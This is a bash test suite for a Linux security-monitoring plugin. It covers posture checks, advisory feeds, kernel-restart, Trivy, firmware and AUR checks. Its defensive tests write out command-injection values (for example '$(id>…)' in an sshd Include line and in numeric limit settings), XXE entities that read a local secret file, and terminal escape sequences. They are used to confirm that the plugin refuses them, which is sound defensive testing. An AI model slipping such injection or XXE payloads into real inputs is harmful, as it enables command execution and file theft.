t "posture-fetch: a switched-off protected_symlinks is a warning" jq -e '.checks[] | select(.id=="kernel") | .status == "warn" and (.detail | test("fs.protected_symlinks=0"))' <<<"$pj"
t "posture-fetch: sshd drop-in wins over the main file (first value)" jq -e '.checks[] | select(.id=="ssh") | .status == "warn" and (.detail | test("root can log in")) and (.detail | test("password logins") | not)' <<<"$pj"
t "posture-fetch: rat-agent.service is reported as bad" jq -e '.checks[] | select(.id=="ioc") | .status == "bad" and (.detail | test("rat-agent"))' <<<"$pj"
# An sshd Include value is config text: it must never run as shell code.
# posture-fetch lowercases values, so the marker folder must be lowercase.
inj=/tmp/cs-sentry-inj-$$-$RANDOM; mkdir -m 700 "$inj"
cp "$P/etc/ssh/sshd_config" "$envp/sshd_config.keep"
# No spaces: posture-fetch splits an Include value on whitespace.
for payload in "\$(id>$inj/m1)" "x';id>$inj/m2;'" "x;id>$inj/m3" "\`id>$inj/m4\`"; do
  printf 'Include %s\nPasswordAuthentication no\n' "$payload" >"$P/etc/ssh/sshd_config"
  posture >/dev/null
done
cp "$envp/sshd_config.keep" "$P/etc/ssh/sshd_config"
t "posture-fetch: an sshd Include value is never run as shell code" bash -c '! ls "$1"/m? >/dev/null 2>&1' _ "$inj"
rm -rf "$inj"
t "posture-fetch: count is warnings plus bad, bad counted apart" jq -e '.ok == true and .bad == 2 and .count == 8' <<<"$pj"
t "posture-fetch: first run records a baseline without warning" jq -e '.checks[] | select(.id=="persistence") | .status == "ok"' <<<"$pj"
t "posture-fetch: package-owned files are left out of the baseline" bash -c "grep -q 'mine.sh' '$envp/state/cyber-sentry-persistence.txt' && ! grep -q 'pkg.sh' '$envp/state/cyber-sentry-persistence.txt'"
echo b >"$H/.config/autostart/b.desktop"
pj=$(posture)
t "posture-fetch: a new autostart entry is flagged" jq -e '.checks[] | select(.id=="persistence") | .status == "warn" and .entries == ["user ~/.config/autostart/b.desktop"]' <<<"$pj"
pj=$(posture --accept)
t "posture-fetch --accept clears the new-entry warning" jq -e '.checks[] | select(.id=="persistence") | .status == "ok"' <<<"$pj"
# Hyprland's Lua config starts programs too; key bindings only run when pressed.
mkdir -p "$H/.config/hypr"
cat >"$H/.config/hypr/autostart.lua" <<'EOF'
-- o.launch_on_start("commented")
o.launch_on_start("one")
hl.on("hyprland.start", function()
  hl.exec_cmd("two")
end)
hl.dispatch(hl.dsp.exec_cmd("three"))
o.bind("SUPER + X", "Four", hl.dsp.exec_cmd("four"))
os.execute("five")
EOF
pj=$(posture)
t "posture-fetch: new Hyprland Lua autostart lines are flagged, comments and key bindings are not" jq -e '.checks[] | select(.id=="persistence") | .status == "warn"
  and ([.entries[] | capture("\"(?<n>[a-z]+)\"\\)+$").n] | sort) == ["five","one","three","two"]' <<<"$pj"
rm "$H/.config/hypr/autostart.lua"
# A clean machine: everything required, ufw on, sshd off.
printf '[options]\nSigLevel = Required DatabaseOptional\n[core]\nInclude = /etc/pacman.d/mirrorlist\n' >"$P/etc/pacman.conf"
echo 'ENABLED=yes' >"$P/etc/ufw/ufw.conf"
cat >"$B/systemctl" <<'EOF'
#!/bin/bash
for a in "$@"; do case $a in is-active) ;; ufw.service) echo active ;; *) echo inactive ;; esac; done
EOF
pj=$(posture)
t "posture-fetch: signed-only repos are ok" jq -e '.checks[] | select(.id=="siglevel") | .status == "ok"' <<<"$pj"
t "posture-fetch: enabled ufw is ok" jq -e '.checks[] | select(.id=="firewall") | .status == "ok"' <<<"$pj"
t "posture-fetch: open ports behind a firewall are info, not a warning" jq -e '.checks[] | select(.id=="ports") | .status == "info"' <<<"$pj"
t "posture-fetch: sshd not running is ok" jq -e '.checks[] | select(.id=="ssh") | .status == "ok"' <<<"$pj"
real_posture=$(SENTRY_TEST_STATE_DIR="$envp/realstate" ./posture-fetch 2>/dev/null)
t "posture-fetch runs on this machine and returns all nine checks" jq -e '.ok == true and (.checks | length) == 9' <<<"$real_posture"

echo
echo "== ghsa-fetch live =="

env6=$(new_env)
mkdir -p "$env6/cache/omarchy-cyber-sentry"
export XDG_RUNTIME_DIR="$env6/cache"

ghsa_out=$(./ghsa-fetch --force 2>&1)
ghsa_json=$(jq -c . <<<"$ghsa_out" 2>/dev/null || echo "{}")

t "ghsa-fetch returns ok:true with a non-trivial count" \
  jq -e '.ok == true and (.count > 50)' <<<"$ghsa_json"
t "ghsa-fetch advisories are deduplicated by id" \
  jq -e '(.advisories | length) == (.advisories | map(.id) | unique | length)' <<<"$ghsa_json"
t "ghsa-fetch advisory carries id, severity, summary, and published date" \
  jq -e '.advisories[0] | (.id | startswith("GHSA-")) and (.severity | length > 0) and (.summary | length > 0) and (.published | length > 0)' <<<"$ghsa_json"
t "ghsa-fetch includes at least one advisory with no CVE assigned" \
  jq -e '[.advisories[] | select(.cve_id == "")] | length > 0' <<<"$ghsa_json"
t "ghsa-fetch severity values are only high or critical" \
  jq -e '[.advisories[].severity] | unique | (. - ["high","critical"]) | length == 0' <<<"$ghsa_json"

export XDG_RUNTIME_DIR="$old_runtime"

echo
echo "== needrestart-fetch =="

env7=$(new_env)
mkdir -p "$env7/bin" "$env7/cache/omarchy-cyber-sentry"
export XDG_RUNTIME_DIR="$env7/cache"

# Absent: the real, unmocked path — SENTRY_TEST_NEEDRESTART unset, and this
# test machine genuinely has no needrestart installed, so this exercises
# the actual candidate-path lookup finding nothing, not just a forced case.
nr_absent_out=$(./needrestart-fetch --force 2>&1)
nr_absent_json=$(jq -c . <<<"$nr_absent_out" 2>/dev/null || echo "{}")
t "kernel check works without needrestart installed" \
  jq -e '.ok == true and .available == true and (.kernelStatus == "current" or .kernelStatus == "outdated")' <<<"$nr_absent_json"

mkdir -p "$env7/mod/1.0-arch1-1" "$env7/mod/2.0-1-other"
echo linux >"$env7/mod/1.0-arch1-1/pkgbase"; echo linux-other >"$env7/mod/2.0-1-other/pkgbase"
touch "$env7/mod/1.0-arch1-1/vmlinuz" "$env7/mod/2.0-1-other/vmlinuz"; echo 1.0-arch1-1 >"$env7/rel"
kstat() { SENTRY_TEST_OSRELEASE="$env7/rel" SENTRY_TEST_MODULES="$env7/mod" ./needrestart-fetch --force | jq -r .kernelStatus; }
t "kernel check ignores a newer kernel from another package" test "$(kstat)" = current
mkdir -p "$env7/mod/1.1-arch1-1"; echo linux >"$env7/mod/1.1-arch1-1/pkgbase"; touch "$env7/mod/1.1-arch1-1/vmlinuz"
t "kernel check sees a newer build of the running kernel" test "$(kstat)" = outdated
rm -r "$env7/mod/1.1-arch1-1" "$env7/mod/1.0-arch1-1"
t "kernel check sees that the running kernel was replaced" test "$(kstat)" = outdated

# --- fix-fetch, from saved answers only
fx=$(new_env); mocked_pacman "$fx"; mkdir -p "$fx/c"
echo '{"containers":{"cna":{"affected":[{"product":"demo","versions":[{"status":"affected","version":"0","lessThan":"2.0","versionType":"semver"}]}]}}}' >"$fx/c/cve-CVE-2026-0001.json"
echo null >"$fx/c/deb-CVE-2026-0001.json"; echo null >"$fx/c/nvd-CVE-2026-0001.json"
fixrun() { FAKE_INSTALLED="$1" SENTRY_TEST_PACMAN="$fx/bin/pacman" SENTRY_FIX_CACHE="$fx/c" https_proxy=http://127.0.0.1:9 ./fix-fetch "$2" | jq -r '.fixed | length'; }
t "fix-fetch: older than the fix is not patched" test "$(fixrun 'demo 1.9-1' CVE-2026-0001:demo:1.5-1)" = 0
t "fix-fetch: upgrading clears it at once" test "$(fixrun 'demo 2.0-1' CVE-2026-0001:demo:1.5-1)" = 1
t "fix-fetch: a fix older than Arch's affected version is not proof" test "$(fixrun 'demo 2.6-1' CVE-2026-0001:demo:2.5-1)" = 0
t "fix-fetch: no data is not proof" test "$(fixrun 'demo 9-1' CVE-2026-0002:demo:1.5-1)" = 0

cat >"$env7/bin/fake-needrestart-current" <<'EOF'
#!/bin/bash
echo "NEEDRESTART-VER: 3.6"
echo "NEEDRESTART-KSTA: 1"
EOF
chmod +x "$env7/bin/fake-needrestart-current"
nr_current_out=$(SENTRY_TEST_NEEDRESTART="$env7/bin/fake-needrestart-current" ./needrestart-fetch --force 2>&1)
nr_current_json=$(jq -c . <<<"$nr_current_out" 2>/dev/null || echo "{}")
t "needrestart-fetch: KSTA 1 maps to kernelStatus current" \
  jq -e '.available == true and .kernelStatus == "current"' <<<"$nr_current_json"

cat >"$env7/bin/fake-needrestart-outdated" <<'EOF'
#!/bin/bash
echo "NEEDRESTART-VER: 3.6"
echo "NEEDRESTART-KSTA: 2"
EOF
chmod +x "$env7/bin/fake-needrestart-outdated"
nr_outdated_out=$(SENTRY_TEST_NEEDRESTART="$env7/bin/fake-needrestart-outdated" ./needrestart-fetch --force 2>&1)
nr_outdated_json=$(jq -c . <<<"$nr_outdated_out" 2>/dev/null || echo "{}")
t "needrestart-fetch: KSTA 2 maps to kernelStatus outdated" \
  jq -e '.available == true and .kernelStatus == "outdated"' <<<"$nr_outdated_json"

cat >"$env7/bin/fake-needrestart-weird" <<'EOF'
#!/bin/bash
echo "NEEDRESTART-VER: 3.6"
echo "NEEDRESTART-KSTA: 3"
EOF
chmod +x "$env7/bin/fake-needrestart-weird"
nr_weird_out=$(SENTRY_TEST_NEEDRESTART="$env7/bin/fake-needrestart-weird" ./needrestart-fetch --force 2>&1)
nr_weird_json=$(jq -c . <<<"$nr_weird_out" 2>/dev/null || echo "{}")
t "needrestart-fetch: unrecognized KSTA code maps to kernelStatus unknown" \
  jq -e '.available == true and .kernelStatus == "unknown"' <<<"$nr_weird_json"

export XDG_RUNTIME_DIR="$old_runtime"

echo
echo "== trivy-fetch =="

env8=$(new_env)
mkdir -p "$env8/bin" "$env8/cache/omarchy-cyber-sentry"
export XDG_RUNTIME_DIR="$env8/cache"

# Absent: the real, unmocked path — SENTRY_TEST_TRIVY unset, and this test
# machine genuinely has no trivy installed, so this exercises the actual
# candidate-path lookup finding nothing, not just a forced case.
trivy_absent_out=$(./trivy-fetch --force 2>&1)
trivy_absent_json=$(jq -c . <<<"$trivy_absent_out" 2>/dev/null || echo "{}")
t "trivy-fetch: ok:true and available:false when trivy isn't installed" \
  jq -e '.ok == true and .available == false and .scanned == 0 and .count == 0' <<<"$trivy_absent_json"

cat >"$env8/bin/fake-trivy-no-runtime" <<'EOF'
#!/bin/bash
echo "should not be invoked" >&2
exit 1
EOF
chmod +x "$env8/bin/fake-trivy-no-runtime"
trivy_noruntime_out=$(SENTRY_TEST_TRIVY="$env8/bin/fake-trivy-no-runtime" SENTRY_TEST_DOCKER=/nonexistent SENTRY_TEST_PODMAN=/nonexistent ./trivy-fetch --force 2>&1)
trivy_noruntime_json=$(jq -c . <<<"$trivy_noruntime_out" 2>/dev/null || echo "{}")
t "trivy-fetch: trivy present but no container runtime is available:true, scanned:0" \
  jq -e '.ok == true and .available == true and .scanned == 0 and .count == 0' <<<"$trivy_noruntime_json"

cat >"$env8/bin/fake-docker" <<'EOF'
#!/bin/bash
if [[ $1 == images ]]; then
  echo "myapp:latest"
  echo "<none>:<none>"
  echo "postgres:16"
fi
EOF
chmod +x "$env8/bin/fake-docker"

cat >"$env8/bin/fake-trivy" <<'EOF'
#!/bin/bash
image=""
for a in "$@"; do image="$a"; done
if [[ $image == myapp:latest ]]; then
  cat <<'JSON'
{"Results":[{"Target":"myapp:latest (debian 12.5)","Vulnerabilities":[{"VulnerabilityID":"CVE-2024-9999","PkgName":"libfoo","InstalledVersion":"1.2.3","FixedVersion":"1.2.4","Severity":"CRITICAL","Title":"libfoo heap overflow","References":["https://example.invalid/cve-2024-9999"]}]}]}
JSON
elif [[ $image == postgres:16 ]]; then
  cat <<'JSON'
{"Results":[{"Target":"postgres:16 (debian 12.5)","Vulnerabilities":[]}]}
JSON
fi
EOF
chmod +x "$env8/bin/fake-trivy"

trivy_scan_out=$(SENTRY_TEST_TRIVY="$env8/bin/fake-trivy" SENTRY_TEST_DOCKER="$env8/bin/fake-docker" ./trivy-fetch --force 2>&1)
trivy_scan_json=$(jq -c . <<<"$trivy_scan_out" 2>/dev/null || echo "{}")
t "trivy-fetch: scans enumerated images, skipping <none> tags" \
  jq -e '.ok == true and .available == true and .scanned == 2' <<<"$trivy_scan_json"
t "trivy-fetch: finding carries id, image, package, versions, severity" \
  jq -e '.findings[0] | (.id == "CVE-2024-9999") and (.image == "myapp:latest") and (.package == "libfoo") and (.installedVersion == "1.2.3") and (.fixedVersion == "1.2.4") and (.severity == "CRITICAL")' <<<"$trivy_scan_json"
t "trivy-fetch: an image with no vulnerabilities contributes nothing" \
  jq -e '[.findings[] | select(.image == "postgres:16")] | length == 0' <<<"$trivy_scan_json"

# Left alone, Trivy asks a registry about an image it can't open locally, which
# names a private image to Docker Hub.
cat >"$env8/bin/spy-trivy" <<EOF
#!/bin/bash
printf '%s\n' "\$*" "telemetry=\${TRIVY_DISABLE_TELEMETRY:-}" "version=\${TRIVY_SKIP_VERSION_CHECK:-}" >>"$env8/trivy.args"
echo '{"Results":[]}'
EOF
chmod +x "$env8/bin/spy-trivy"
SENTRY_TEST_TRIVY="$env8/bin/spy-trivy" SENTRY_TEST_DOCKER="$env8/bin/fake-docker" ./trivy-fetch --force >/dev/null 2>&1
t "trivy-fetch: images are only read from local stores, never looked up in a registry" \
  bash -c "grep -q -- '--image-src docker,podman,containerd ' '$env8/trivy.args' && ! grep -q remote '$env8/trivy.args'"
t "trivy-fetch: Trivy's usage data and version check are off" \
  bash -c "grep -qx 'telemetry=true' '$env8/trivy.args' && grep -qx 'version=true' '$env8/trivy.args'"

export XDG_RUNTIME_DIR="$old_runtime"

echo
echo "== alerts-fetch fixture =="

env3=$(new_env)
mkdir -p "$env3/cache/omarchy-cyber-sentry"

# Create a small RSS fixture
cat >"$env3/cache/omarchy-cyber-sentry/alerts-cache.xml" <<'XMLEOF'
<?xml version="1.0" encoding="UTF-8"?>
<rss version="2.0">
  <channel>
    <title>NCSC Security Advisories</title>
    <item>
      <title>NCSC-2026-0001 [1.00] [M/H] Vulnerability in OpenSSL</title>
      <link>https://advisories.ncsc.nl/advisory?id=NCSC-2026-0001</link>
      <pubDate>Thu, 20 Aug 2026 08:47:27 +0000</pubDate>
      <description>OpenSSL has multiple vulnerabilities.</description>
    </item>
    <item>
      <title>NCSC-2026-0002 [1.00] [M/M] Issue in Firefox</title>
      <link>https://advisories.ncsc.nl/advisory?id=NCSC-2026-0002</link>
      <pubDate>Wed, 19 Aug 2026 12:00:00 +0000</pubDate>
      <description>Firefox update available.</description>
    </item>
  </channel>
</rss>
XMLEOF

# Create a pre-parsed JSON to test the output format
cat >"$env3/cache/omarchy-cyber-sentry/alerts-parsed.json" <<'EOF'
{"ok":true,"source":"alerts","count":2,"checkedAt":"2026-08-20T18:00:00Z","advisories":[{"title":"NCSC-2026-0001 [1.00] [M/H] Vulnerability in OpenSSL","link":"https://advisories.ncsc.nl/advisory?id=NCSC-2026-0001","date":"2026-08-20T08:47:27Z"},{"title":"NCSC-2026-0002 [1.00] [M/M] Issue in Firefox","link":"https://advisories.ncsc.nl/advisory?id=NCSC-2026-0002","date":"2026-08-19T12:00:00Z"}]}
EOF
export XDG_RUNTIME_DIR="$env3/cache"

alerts_out=$(./alerts-fetch 2>&1)
alerts_json=$(jq -c . <<<"$alerts_out" 2>/dev/null || echo "{}")
t "alerts-fetch returns 2 advisories from fixture" \
  jq -e '.ok == true and .count == 2' <<<"$alerts_json"
t "alerts-fetch has title and link fields" \
  jq -e '.advisories[0] | (.title | length > 0) and (.link | length > 0)' <<<"$alerts_json"

unset XDG_RUNTIME_DIR
export XDG_RUNTIME_DIR="$old_runtime"

echo
echo "== text safety =="
t "every Text block in the panel is plain text" \
  test "$(grep -cE '(^|[^A-Za-z])Text \{' Panel.qml)" = "$(grep -A1 -E '(^|[^A-Za-z])Text \{' Panel.qml | grep -c 'textFormat: Text.PlainText')"
t "the bar tooltip is cleaned" grep -q 'tooltipText: SentryModel.safeText(root.summary)' Panel.qml
t "notifications are cleaned" grep -q 'SentryModel.notifyText(headline, 200), SentryModel.notifyText(body, 500)' Panel.qml

echo
echo "== attacks (fake feeds, no network) =="
# Limits read from the environment end up in bash arithmetic, which runs a
# command hidden in a value: every script must refuse one that isn't a number.
envl=$(new_env); chmod 700 "$envl"
mkdir -p "$envl/omarchy-cyber-sentry"; echo '[]' >"$envl/omarchy-cyber-sentry/arch-advisories.json"   # (its age is compared with the limit)
for pair in arch-fetch:SENTRY_ARCH_TTL kev-fetch:SENTRY_KEV_TTL osv-fetch:SENTRY_OSV_MAX_PACKAGES trivy-fetch:SENTRY_TRIVY_MAX_IMAGES eol-fetch:SENTRY_MAX_STALE; do
  lj=$(env XDG_RUNTIME_DIR="$envl" "${pair#*:}=PATH[\$(touch $envl/ran)]" timeout 20 "./${pair%%:*}" 2>/dev/null)
  t "${pair%%:*}: a ${pair#*:} that isn't a number is refused" jq -e '.ok == false and (.error | endswith("must be a whole number"))' <<<"$lj"
done
t "a command hidden in a limit setting is never run" test ! -e "$envl/ran"
t "integrity-check: the test override is ignored as root" grep -qF '[[ $EUID != 0 && -n ${SENTRY_TEST_PACMAN:-} ]] && pacman_bin=' integrity-check
at=$(new_env); cp -a "$ROOT/." "$at/plugin"; AX="$at/x"; mkdir -p "$AX"
cat >"$at/curl" <<'EOF'
#!/bin/bash
[[ -n ${FAKE_LAST:-} && $* == *"startIndex=50"* ]] && FAKE=$FAKE_LAST
o="" w=0; while (($#)); do case $1 in -o) o=$2; shift;; -w) w=1; shift;; esac; shift; done
if [[ -n $o ]]; then cat "$FAKE" >"$o"; else cat "$FAKE"; fi; ((w)) && printf 200; exit 0
EOF
printf '#!/bin/bash\necho "sudo 1.0-1"\n' >"$at/pacman"; chmod +x "$at/curl" "$at/pacman"
sed -i "s#^readonly SENTRY_BIN_CURL=.*#readonly SENTRY_BIN_CURL=$at/curl#; s#^readonly SENTRY_BIN_SLEEP=.*#readonly SENTRY_BIN_SLEEP=/usr/bin/true#" "$at/plugin/_sentry-lib.sh"
attack() { local d; d=$(mktemp -d "$at/run.XXXX"); FAKE=$1 XDG_RUNTIME_DIR=$d SENTRY_FIX_CACHE=$d/fix SENTRY_TEST_PACMAN="$at/pacman" timeout 60 "$at/plugin/$2" "${@:3}" 2>/dev/null; }

echo TOPSECRET >"$AX/secret"
xxe() { printf '<?xml version="1.0" encoding="%s"?>\n<!DOCTYPE rss [<!ENTITY x SYSTEM "file://%s">]>\n<rss><channel><item><title>T &x;</title><link>https://a</link><pubDate>%s</pubDate></item></channel></rss>' "$1" "$AX/secret" "$(date -uR)"; }
for enc in UTF-8 UTF-16 UTF-16LE UTF-16BE UTF-32 IBM037 UTF-7 ISO-8859-1; do
  xxe "$enc" | iconv -f UTF-8 -t "$enc" >"$AX/xxe.xml" 2>/dev/null
  t "alerts-fetch can't be made to read a file ($enc)" jq -e '.ok == false' <<<"$(attack "$AX/xxe.xml" alerts-fetch)"
done
printf '<?xml version="1.0" encoding="UTF-8"?>\n<rss><channel><item><title>Good\n one</title><link>https://a</link><pubDate>%s</pubDate></item></channel></rss>' "$(date -uR)" >"$AX/good.xml"
t "alerts-fetch still reads a normal feed" jq -e '.count == 1 and .advisories[0].title == "Good one"' <<<"$(attack "$AX/good.xml" alerts-fetch)"

real='{"name":"AVG-REAL","packages":["sudo"],"status":"Fixed","severity":"Critical","affected":"1","fixed":"9999-1","issues":["CVE-2026-1"]}'
n=0
for bad in '{"name":"","packages":["sudo"],"status":"Fixed","severity":"Low","fixed":"9999","issues":[]}' '{"name":"N","packages":"str"}' \
  '{"name":"N","packages":["sudo"],"status":"Fixed","severity":{"a":1},"fixed":"9999"}' '"text"' 'null' '[]' '{"name":"@","packages":["sudo"],"status":"Fixed","fixed":"9999"}' \
  '{"name":"A\nB","packages":["sudo"],"status":"Fixed","severity":"Low","fixed":"9999","issues":[]}' '{"name":"N","packages":["sudo"],"status":"Fixed","issues":5}' \
  '{"name":"N\n","packages":["sudo"],"status":"Fixed","fixed":"9999","issues":[]}' '{"name":"N","packages":["sudo"],"status":"Fixed","type":"a\u001fb","fixed":"9999"}' '{"name":"N","packages":["sudo"],"status":"Fixed","fixed":"--help"}'; do
  n=$((n + 1)); echo "[$bad,$real]" >"$AX/mix.json"
  t "bad Arch entry $n can't hide or fake a warning" jq -e '[.advisories[].name] == ["AVG-REAL"] and .failed == 1' <<<"$(attack "$AX/mix.json" arch-fetch)"
done
jq -nc '[range(0;60000)|{name:"AVG-\(.)",packages:["other"],status:"Vulnerable",severity:"High",affected:"1",fixed:null,issues:["CVE-2020-\(.)"]}]' >"$AX/big.json"
t "a huge Arch feed still finishes" jq -e '.ok == true and .count == 0' <<<"$(attack "$AX/big.json" arch-fetch)"
jq -nc '[range(0;1500)|{name:"AVG-\(.)",packages:["sudo"],status:"Vulnerable",severity:"High",affected:"0.5",fixed:null,issues:["CVE-2020-\(.)"]}]' >"$AX/mid.json"
t "1500 matching Arch entries are all reported" jq -e '.ok == true and (.unconfirmed | length) == 1500' <<<"$(attack "$AX/mid.json" arch-fetch)"
sed 's/AVG-/BIG-/g' "$AX/big.json" | sed 's/"other"/"sudo"/g' >"$AX/over.json"
t "an impossible number of matches is an error, not a hang" jq -e '.ok == false' <<<"$(attack "$AX/over.json" arch-fetch)"
t "every panel check has a time limit" test "$(grep -cE 'command = \[(arch|kev|nvd|alerts|osv|ghsa|needrestart|trivy|aur|restart|firmware|epss|exploitdb|fix|cve)Path' Panel.qml)" = 0

# NVD lists oldest first: past the limit, the newest page must be the one kept.
nvdpage() { jq -nc --arg id "$1" --argjson n "$2" '{totalResults:$n,vulnerabilities:[{cve:{id:$id,published:"2026-01-01"}}]}'; }
nvdpage CVE-2026-1 250 >"$AX/nvd1.json"; nvdpage CVE-2026-2 250 >"$AX/nvd2.json"; nvdpage CVE-2026-3 200 >"$AX/nvd3.json"
t "nvd-fetch: with more results than the limit, the newest are kept" jq -e '[.cves[].id] == ["CVE-2026-2"]' <<<"$(FAKE_LAST="$AX/nvd2.json" attack "$AX/nvd1.json" nvd-fetch)"
t "nvd-fetch: at the limit one page is enough" jq -e '[.cves[].id] == ["CVE-2026-3"]' <<<"$(FAKE_LAST="$AX/nvd2.json" attack "$AX/nvd3.json" nvd-fetch)"

fixans() { echo "{\"containers\":{\"cna\":{\"affected\":$1}}}" >"$AX/fix.json"; attack "$AX/fix.json" fix-fetch CVE-2026-1001:sudo | jq -r '.fixed | length'; }
lt='{"status":"affected","version":"0","lessThan":"0.9"}'
t "fix-fetch ignores an entry that names no product" test "$(fixans "[{\"versions\":[$lt]}]")" = 0
t "fix-fetch accepts an unnamed product with a matching package name" test "$(fixans "[{\"packageName\":\"sudo\",\"versions\":[$lt]}]")" = 1
t "fix-fetch: an inclusive affected range is not proof" test "$(fixans "[{\"versions\":[$lt]},{\"product\":\"sudo\",\"versions\":[$lt,{\"status\":\"affected\",\"version\":\"0\",\"lessThanOrEqual\":\"1.0\"}]}]")" = 0
t "fix-fetch: an open affected version is not proof" test "$(fixans "[{\"product\":\"sudo\",\"versions\":[$lt,{\"status\":\"affected\",\"version\":\"1.0\"}]}]")" = 0
t "fix-fetch: affected by default is not proof" test "$(fixans "[{\"product\":\"sudo\",\"defaultStatus\":\"affected\",\"versions\":[$lt]}]")" = 0
t "fix-fetch: an unreadable range is not proof" test "$(fixans "[{\"product\":\"sudo\",\"versions\":[$lt,{\"status\":\"affected\",\"lessThan\":\"*\"}]}]")" = 0

echo '[{"name":"A","packages":["sudo"],"status":"Fixed","severity":"High","type":"\u001b]0;HACK\u0007","affected":"1","fixed":"9999-\u001b[31mX","issues":[]}]' >"$AX/esc.json"
# Feed the display step directly too, in case the Arch checks ever loosen.
printf '#!/bin/bash\nprintf %%s '"'"'{"ok":true,"count":1,"advisories":[{"severity":"\\u001b]0;HACK\\u0007High","packages":"p\\u009b2J","fixed":"1\\u001b[31m"}]}'"'"'\n' >"$at/plugin/arch-fetch.fake"; chmod +x "$at/plugin/arch-fetch.fake"
t "Arch check drops control codes" jq -e '.count == 0 and .failed == 1' <<<"$(attack "$AX/esc.json" arch-fetch)"
mv "$at/plugin/arch-fetch.fake" "$at/plugin/arch-fetch"
cli=$(TERM=dumb attack "$AX/esc.json" cyber-sentry-status | grep -a HACK)
t "terminal command shows the row" test -n "$cli"
t "terminal command removes control codes" test "$(printf %s "$cli" | LC_ALL=C tr -d '\040-\176' | wc -c)" = 0

echo
echo "== aur, restart and firmware checks =="
nx=$(new_env); mkdir -p "$nx/omarchy-cyber-sentry" "$nx/proc/1" "$nx/proc/2"
cat >"$nx/pacman" <<'EOF'
#!/bin/bash
case $1 in -Qi) echo "Install Date    : Thu Jun 11 2026";; -Qm) printf 'evil-bin 1-1\nfine 2-1\n';; *) echo "fine 2-1";; esac
EOF
chmod +x "$nx/pacman"; echo evil-bin >"$nx/omarchy-cyber-sentry/aur-bad-list.txt"
naur=$(XDG_RUNTIME_DIR="$nx" SENTRY_TEST_PACMAN="$nx/pacman" ./aur-fetch)
t "aur-fetch finds a listed package with its install date" \
  jq -e '.count == 1 and .checked == 2 and .hits[0].name == "evil-bin" and (.hits[0].installed | contains("2026"))' <<<"$naur"
t "aur-fetch matches whole names only" jq -e 'all(.hits[]; .name != "fine")' <<<"$naur"
nx2=$(new_env)
t "aur-fetch offline with nothing saved is an error" \
  jq -e '.ok == false' <<<"$(XDG_RUNTIME_DIR="$nx2" https_proxy=http://127.0.0.1:9 ./aur-fetch)"
echo '7f00-7f01 r-xp 00000000 00:00 1   /usr/lib/libssl.so.3 (deleted)' >"$nx/proc/1/maps"; echo oldapp >"$nx/proc/1/comm"
echo '7f00-7f01 r-xp 00000000 00:00 1   /usr/lib/libssl.so.3' >"$nx/proc/2/maps"; echo newapp >"$nx/proc/2/comm"
t "restart-fetch lists only programs on replaced libraries" \
  jq -e '.programs == ["oldapp"]' <<<"$(SENTRY_TEST_PROC="$nx/proc" ./restart-fetch)"
t "restart-fetch that can read nothing is an error" \
  jq -e '.ok == false' <<<"$(SENTRY_TEST_PROC="$nx2" ./restart-fetch)"
cat >"$nx/fw" <<'EOF'
#!/bin/bash
[[ $1 == refresh ]] && exit 1
echo '{"Devices":[{"Name":"BIOS","Version":"1","Releases":[{"Version":"2","Issues":["CVE-2026-0001"]}]}]}'
EOF
printf '#!/bin/bash\nexit 1\n' >"$nx/fwbad"; chmod +x "$nx/fw" "$nx/fwbad"; echo x >"$nx/meta"; touch -d '40 days ago' "$nx/oldmeta"; echo x >"$nx/oldmeta"; touch -d '40 days ago' "$nx/oldmeta"
fwrun() { XDG_RUNTIME_DIR="$nx" SENTRY_TEST_FWUPD="$nx/$1" SENTRY_TEST_FWUPD_META="$nx/$2" ./firmware-fetch --force; }
t "firmware-fetch lists an update" jq -e '.count == 1 and .updates[0].next == "2" and .stale == false' <<<"$(fwrun fw meta)"
t "firmware-fetch marks an old list stale" jq -e '.stale == true' <<<"$(fwrun fw oldmeta)"
t "firmware-fetch failure is an error" jq -e '.ok == false' <<<"$(fwrun fwbad meta)"

echo
echo "== manifest.json =="

t "manifest.json is valid JSON" \
  jq -e '.schemaVersion == 1 and .version == "2.8.0"' "$ROOT/manifest.json"
t "manifest.json has all new settings" \
  jq -e '(.barWidget.defaults.nvdEnabled != null) and (.barWidget.defaults.alertsEnabled != null) and (.barWidget.defaults.epssEnabled != null) and (.barWidget.defaults.exploitdbEnabled != null) and (.barWidget.defaults.showKevBadge != null) and (.barWidget.defaults.kevRecentDays != null) and (.barWidget.defaults.kevAffectsMeOnly != null) and (.barWidget.defaults.osvEnabled != null) and (.barWidget.defaults.ghsaEnabled != null) and (.barWidget.defaults.needrestartEnabled != null) and (.barWidget.defaults.trivyEnabled != null)' "$ROOT/manifest.json"
t "manifest.json has the trend/watchlist/digest/dnd settings" \
  jq -e '(.barWidget.defaults.showTrend != null) and (.barWidget.defaults.digestEnabled != null) and (.barWidget.defaults.digestIntervalDays != null) and (.barWidget.defaults.dndEnabled != null) and (.barWidget.defaults.dndStart != null) and (.barWidget.defaults.dndEnd != null)' "$ROOT/manifest.json"
t "manifest.json schema keys match defaults keys exactly" \
  jq -e '(.barWidget.defaults | keys | sort) == (.barWidget.schema | map(.key) | sort)' "$ROOT/manifest.json"

echo
echo "== result: $pass passed, $fail failed =="
if [[ $fail -gt 0 ]]; then
  printf '  failed: %s\n' "${fails[@]}"
  exit 1
fi
exit 0
